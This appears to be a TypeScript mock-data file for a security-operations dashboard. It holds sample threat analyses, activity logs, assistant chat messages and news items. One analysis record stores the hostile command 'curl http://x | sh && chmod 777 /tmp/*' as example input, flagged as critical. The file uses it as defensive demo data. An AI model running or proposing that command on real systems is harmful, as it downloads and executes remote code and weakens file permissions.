import { ActivityLog, AnalysisRecord, AIRecommendation, ChatMessage, DBModelCard, NotificationItem, SecurityNewsItem, ThreatCategory, ThreatIntelSummary, User } from '@/types';

export const threatCategories: ThreatCategory[] = [
  { name: 'Phishing', count: 38, color: '#4DA3FF' },
  { name: 'Malware', count: 26, color: '#FF5D5D' },
  { name: 'Credential Theft', count: 19, color: '#FFB547' },
  { name: 'Data Exfiltration', count: 11, color: '#3DDCFF' },
  { name: 'Suspicious Login', count: 16, color: '#2ED47A' },
];

export const activityFeed: ActivityLog[] = [
  { id: 'act-1', timestamp: '2 min ago', event: 'Suspicious login from anomalous geo location', severity: 'high', source: 'Identity' },
  { id: 'act-2', timestamp: '6 min ago', event: 'Malicious URL flagged during analysis', severity: 'critical', source: 'URL Analyzer' },
  { id: 'act-3', timestamp: '14 min ago', event: 'Brute-force pattern detected in auth logs', severity: 'high', source: 'Log Analyzer' },
  { id: 'act-4', timestamp: '21 min ago', event: 'New AI recommendation generated', severity: 'medium', source: 'AI Assistant' },
  { id: 'act-5', timestamp: '34 min ago', event: 'File hash matched known IOC', severity: 'critical', source: 'File Analyzer' },
];

export const notifications: NotificationItem[] = [
  { id: 'note-1', title: 'Critical alert escalated', message: 'Two phishing campaigns share the same sender infrastructure.', severity: 'critical', time: 'Now', unread: true },
  { id: 'note-2', title: 'AI model updated', message: 'Threat explanation model v2.8 deployed successfully.', severity: 'low', time: '12m', unread: true },
  { id: 'note-3', title: 'Database latency elevated', message: 'Analytics DB response time increased to 182ms.', severity: 'medium', time: '44m', unread: false },
];

export const analyses: AnalysisRecord[] = [
  {
    id: 'ana-1',
    type: 'url',
    title: 'Suspicious login portal clone',
    input: 'https://secure-login-verify.example.com',
    riskScore: 91,
    phishingProbability: 96,
    severity: 'critical',
    confidence: 94,
    summary: 'Domain impersonation, redirect chaining, and brand misuse indicate a high-confidence phishing attempt.',
    recommendations: ['Block domain at perimeter', 'Add IOC to threat intel feed', 'Notify affected users'],
    createdAt: '2026-06-17 09:22',
  },
  {
    id: 'ana-2',
    type: 'email',
    title: 'Credential reset lure',
    input: 'Subject: Immediate password reset required',
    riskScore: 84,
    phishingProbability: 91,
    severity: 'high',
    confidence: 88,
    summary: 'Urgency language, sender mismatch, and embedded link tracking signal social engineering.',
    recommendations: ['Quarantine message', 'Inspect sender headers', 'Search similar mailboxes'],
    createdAt: '2026-06-17 08:48',
  },
  {
    id: 'ana-3',
    type: 'command',
    title: 'Potentially destructive shell command',
    input: 'curl http://x | sh && chmod 777 /tmp/*',
    riskScore: 97,
    severity: 'critical',
    confidence: 97,
    summary: 'The command downloads remote content and executes it while weakening filesystem permissions.',
    recommendations: ['Isolate endpoint', 'Review execution context', 'Collect process lineage'],
    createdAt: '2026-06-17 08:15',
  },
  {
    id: 'ana-4',
    type: 'log',
    title: 'Brute-force auth sequence',
    input: 'auth.log batch',
    riskScore: 76,
    severity: 'high',
    confidence: 83,
    summary: 'Repeated authentication failures followed by a successful login suggest credential stuffing behavior.',
    recommendations: ['Enable MFA challenge', 'Block source IPs', 'Investigate account access'],
    createdAt: '2026-06-17 07:50',
  },
  {
    id: 'ana-5',
    type: 'file',
    title: 'Text file with embedded suspicious instructions',
    input: 'incident-notes.txt',
    riskScore: 72,
    severity: 'medium',
    confidence: 79,
    summary: 'The document contains obfuscated commands and references to suspicious infrastructure.',
    recommendations: ['Review surrounding downloads', 'Inspect referenced URLs', 'Preserve file evidence'],
    createdAt: '2026-06-17 07:11',
  },
];

export const monthlyThreatTrend = [
  { month: 'Jan', threats: 34, analyses: 120 },
  { month: 'Feb', threats: 41, analyses: 138 },
  { month: 'Mar', threats: 39, analyses: 152 },
  { month: 'Apr', threats: 53, analyses: 176 },
  { month: 'May', threats: 61, analyses: 201 },
  { month: 'Jun', threats: 58, analyses: 224 },
];

export const riskHistory = [
  { day: 'Mon', score: 72 },
  { day: 'Tue', score: 77 },
  { day: 'Wed', score: 71 },
  { day: 'Thu', score: 84 },
  { day: 'Fri', score: 79 },
  { day: 'Sat', score: 88 },
  { day: 'Sun', score: 85 },
];

export const analysisVolume = [
  { hour: '00', volume: 14 },
  { hour: '04', volume: 12 },
  { hour: '08', volume: 44 },
  { hour: '12', volume: 66 },
  { hour: '16', volume: 61 },
  { hour: '20', volume: 39 },
];

export const assistantConversation: ChatMessage[] = [
  {
    id: 'msg-1',
    role: 'assistant',
    content: 'I can help interpret alerts, explain detections, and draft response summaries. Ask me about a URL, email, command, log, or incident.',
    createdAt: '09:00',
    citations: ['Threat model 2.8', 'IOC feed: 17 correlated indicators'],
  },
  {
    id: 'msg-2',
    role: 'user',
    content: 'Explain why the latest URL is high risk and what I should do next.',
    createdAt: '09:01',
  },
  {
    id: 'msg-3',
    role: 'assistant',
    content: 'The domain impersonates a known login portal, uses a deceptive certificate pattern, and redirects through a suspicious CDN path. Block the domain, add it to IOC watchlists, and alert affected users.',
    createdAt: '09:01',
    citations: ['Domain reputation score: 12/100', 'Redirect chain depth: 4'],
  },
];

export const dbModels: DBModelCard[] = [
  { name: 'Users', description: 'Authenticated operators and analysts.', fields: ['id', 'name', 'email', 'role', 'team', 'createdAt'] },
  { name: 'Analyses', description: 'All threat analysis submissions.', fields: ['id', 'type', 'input', 'riskScore', 'severity', 'confidence'] },
  { name: 'ThreatReports', description: 'Exportable summarized findings.', fields: ['id', 'analysisId', 'reportType', 'status', 'exportFormat'] },
  { name: 'ThreatCategories', description: 'Classification groups for analytics.', fields: ['id', 'name', 'count', 'color'] },
  { name: 'ActivityLogs', description: 'System and user activity stream.', fields: ['id', 'timestamp', 'event', 'severity', 'source'] },
  { name: 'Notifications', description: 'Alert and update delivery records.', fields: ['id', 'title', 'message', 'severity', 'unread'] },
  { name: 'AIConversations', description: 'Assistant threads and messages.', fields: ['id', 'conversationId', 'role', 'content', 'createdAt'] },
];

export const aiRecommendations: AIRecommendation[] = [
  { id: 'rec-1', title: 'Block phishing infrastructure', action: 'Add 3 correlated domains to perimeter deny list.', priority: 'Immediate' },
  { id: 'rec-2', title: 'Enforce MFA on auth anomalies', action: '12 accounts show credential stuffing patterns.', priority: 'High' },
  { id: 'rec-3', title: 'Review CDN redirect chains', action: 'URL analyzer flagged 4-hop redirect obfuscation.', priority: 'Medium' },
];

export const securityNews: SecurityNewsItem[] = [
  { id: 'news-1', title: 'CISA releases advisory on QR-code phishing', summary: 'Attackers embed malicious QR codes in corporate email templates.', source: 'CISA', time: '2h ago' },
  { id: 'news-2', title: 'Critical RCE patch for edge appliances', summary: 'Vendor patch available; exploit activity observed in the wild.', source: 'Threat Intel Feed', time: '5h ago' },
  { id: 'news-3', title: 'AI-generated phishing lures surge 34%', summary: 'LLM-crafted emails bypass traditional keyword filters.', source: 'CyberShield AI', time: '1d ago' },
];

export const threatIntelSummary: ThreatIntelSummary = {
  headline: 'Phishing campaigns dominate this week',
  summary: 'AI analysis correlates 38 phishing events with shared CDN infrastructure and brand impersonation patterns across finance and HR-themed lures.',
  emergingThreats: ['QR-code phishing in corporate mail', 'Credential stuffing after hours', 'Obfuscated shell download chains'],
};

export const attackClassifications: Record<string, string[]> = {
  url: ['Phishing', 'Brand Impersonation', 'Redirect Chain'],
  email: ['Social Engineering', 'Credential Harvest', 'Spoofed Sender'],
  command: ['Remote Code Execution', 'Privilege Escalation', 'Data Destruction'],
  log: ['Brute Force', 'Credential Stuffing', 'Lateral Movement'],
  file: ['Malware Dropper', 'Obfuscated Payload', 'IOC Reference'],
};

export const currentUser: User = {
  id: 'user-1',
  name: 'Alex Morgan',
  email: 'alex.morgan@cybershield.enterprise',
  role: 'Senior SOC Analyst',
  team: 'Blue Team Operations',
  apiKeys: ['sk-live-8f2e••••••••••', 'ai-model-2.8••••••'],
};
